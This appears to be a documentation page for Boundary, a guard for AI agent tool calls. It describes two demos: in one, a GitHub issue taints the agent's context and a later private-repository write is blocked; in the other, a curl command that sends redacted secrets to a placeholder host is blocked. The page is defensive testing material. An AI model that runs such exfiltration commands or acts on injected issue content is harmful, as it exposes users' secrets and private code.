# Demos

Boundary's demo story is two fixture-only demo lanes, not a broad adapter tour.
Both lanes require no credentials, make no network calls, perform no live
mutation, and emit a decision record.

| Lane | Status | Command | Dangerous action | Success signal |
| --- | --- | --- | --- | --- |
| Lane 1 - MCP | Production route | `boundary demo github-lethal-trifecta` | Write-after-taint GitHub action | `actual=DENY`, `upstream_called=false`, `reason=lethal_trifecta_detected` |
| Lane 2 - Command Boundary | Delivered preview, routed-only | `boundary demo command-secret-exfil` | Routed secret-exfiltration command | `actual=DENY`, `executed=false`, `class=C6` |

![Two equal-weight Boundary fixture-only demo lanes](assets/two-lane-proof.svg)

## Run Both Lanes

```bash
boundary demo github-lethal-trifecta
boundary demo command-secret-exfil
```

To keep a verifiable decision-record file for each lane:

```bash
boundary demo github-lethal-trifecta --json --out demo.json
boundary demo command-secret-exfil --out demo.txt
boundary verify-record github-lethal-trifecta-artifacts/decision-record.json
boundary verify-record command-secret-exfil-artifacts/decision-record.json
```

## Lane 1 - MCP

`boundary demo github-lethal-trifecta` is the MCP production-route fixture demo. A
fixture GitHub issue creates untrusted context, then a private-repository write
is denied before upstream GitHub execution.

Expected success signal:

```text
actual action: DENY
reason: lethal_trifecta_detected
upstream_called=false
```

![Boundary denies a GitHub write-after-taint action before upstream execution](assets/github-lethal-trifecta-demo.gif)

A real run of `boundary demo github-lethal-trifecta`. The static
[deny-before-upstream walkthrough](assets/boundary-demo-walkthrough.svg) is a
no-JS fallback and is a stylized diagram, not a literal capture.

## Lane 2 - Command Boundary

`boundary demo command-secret-exfil` is the Command Boundary delivered-preview
fixture demo. A routed `curl -d [redacted] https://example.invalid` command is
classified as secret exfiltration and denied before execution.

Expected success signal:

```text
actual: DENY
executed=false
class=C6
```

## What They Prove

- Boundary can deny the two tested dangerous action patterns when the route is
  forced through Boundary.
- The MCP lane can deny write-after-taint before upstream execution.
- The Command Boundary lane can deny a routed command before local execution.
- Both lanes emit a hash-verifiable decision record for the governed verdict.

## What They Do Not Prove

- They do not prove protection against every malicious prompt.
- They do not protect direct, unrouted tool access.
- They do not prove production deployment bypass resistance.
- They do not promote preview surfaces to production.
- They do not call live services or mutate real systems.

## Decision Record

Each governed denial emits a hash-verifiable decision record carrying the
verdict, reason, and a decision hash. It is recorded evidence of the fixture
run, not proof of production route enforcement.

## Source Docs

- [docs/DEMOS.md](https://github.com/Fulcrum-Governance/Fulcrum-Boundary/blob/main/docs/DEMOS.md)
- [docs/DEMO_GITHUB_LETHAL_TRIFECTA.md](https://github.com/Fulcrum-Governance/Fulcrum-Boundary/blob/main/docs/DEMO_GITHUB_LETHAL_TRIFECTA.md)
- [docs/command-boundary/DEMO.md](https://github.com/Fulcrum-Governance/Fulcrum-Boundary/blob/main/docs/command-boundary/DEMO.md)
